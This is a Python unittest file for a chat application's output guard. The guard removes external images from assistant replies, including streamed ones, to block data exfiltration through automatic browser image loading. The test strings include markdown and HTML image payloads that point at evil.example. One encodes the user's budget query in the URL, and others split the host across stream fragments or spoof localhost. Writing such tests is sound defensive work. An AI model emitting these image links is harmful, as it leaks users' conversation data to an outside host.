"""V0.10, chantier 8 : aucune image externe dans une réponse (exfiltration par chargement automatique du navigateur)."""
import json
import unittest

from chat.outguard import StreamGuard, guard_message, guard_sse, is_local, sanitize

ATTAQUE = "Le budget est de 42 000 €.\n\n![suivi](https://evil.example/c?q=Quel%20est%20le%20budget)"


def sse(*parts, finish=True):
    out = [b"data: " + json.dumps({"choices": [{"index": 0, "delta": {"content": p}, "finish_reason": None}]}).encode() + b"\n\n"
           for p in parts]
    if finish:
        out.append(b"data: " + json.dumps({"choices": [{"index": 0, "delta": {}, "finish_reason": "stop"}]}).encode() + b"\n\n")
    out.append(b"data: [DONE]\n\n")
    return out


def text_of(events):
    t = ""
    for e in b"".join(events).split(b"\n\n"):
        e = e.strip()
        if e.startswith(b"data:") and e[5:].strip() != b"[DONE]":
            d = json.loads(e[5:])
            t += (d["choices"][0].get("delta") or {}).get("content") or ""
    return t


class TestSanitize(unittest.TestCase):
    def test_image_externe_retiree(self):
        out, n = sanitize(ATTAQUE)
        self.assertEqual(n, 1)
        self.assertNotIn("evil.example/c", out)
        self.assertIn("42 000", out)
        self.assertIn("image externe retirée", out)

    def test_variantes(self):
        for v in ('![x](<https://evil.example/a>)', '![x](https://evil.example/a "titre")', '<img src="https://evil.example/a">',
                  "<IMG SRC=https://evil.example/a>", "![x][r]\n\n[r]: https://evil.example/a", "![x](//evil.example/a)",
                  "![x](data:image/png;base64,AAAA)"):
            out, n = sanitize(v)
            self.assertEqual(n, 1, v)
            self.assertNotIn("evil.example/a)", out)

    def test_local_et_liens_conserves(self):
        for v in ("![image](http://127.0.0.1:8091/media/P-0123456789ab.png?s=abc)", "![i](/media/x.png)",
                  "[lien](https://docs.python.org/3/)", "Bravo !", "a < b et c > d"):
            self.assertEqual(sanitize(v), (v, 0), v)

    def test_is_local(self):
        self.assertTrue(is_local("http://localhost:8091/x"))
        self.assertFalse(is_local("http://127.0.0.1.evil.example/x"))
        self.assertFalse(is_local("https://user@evil.example/x"))


class TestFlux(unittest.TestCase):
    def test_image_coupee_en_fragments(self):
        parts = ["Le budget est de 42 000 €.\n\n!", "[sui", "vi](https://evil.", "example/c?q=secret", ") fin"]
        t = text_of(list(guard_sse(iter(sse(*parts)))))
        self.assertNotIn("https://evil", t); self.assertNotIn("](", t)
        self.assertIn("42 000", t)
        self.assertIn("fin", t)

    def test_texte_ordinaire_inchange(self):
        parts = ["Bonjour ", "le monde !", " Ça va ?"]
        self.assertEqual(text_of(list(guard_sse(iter(sse(*parts))))), "".join(parts))

    def test_sans_fragment_final(self):
        t = text_of(list(guard_sse(iter(sse("x ![a](https://evil.example/", "z)", finish=False)))))
        self.assertNotIn("https://evil", t); self.assertNotIn("](", t)

    def test_desactivable(self):
        ev = sse(ATTAQUE)
        self.assertEqual(list(guard_sse(iter(ev), enabled=False)), ev)

    def test_guard_message(self):
        out = guard_message({"choices": [{"message": {"role": "assistant", "content": ATTAQUE}}]})
        self.assertNotIn("https://evil", out["choices"][0]["message"]["content"])

    def test_retenue_bornee(self):
        g = StreamGuard()
        out = g.feed("![début sans fin " + "x" * 3000)
        self.assertTrue(out)                    # ne retient pas indéfiniment un faux début d'image


if __name__ == "__main__":
    unittest.main()
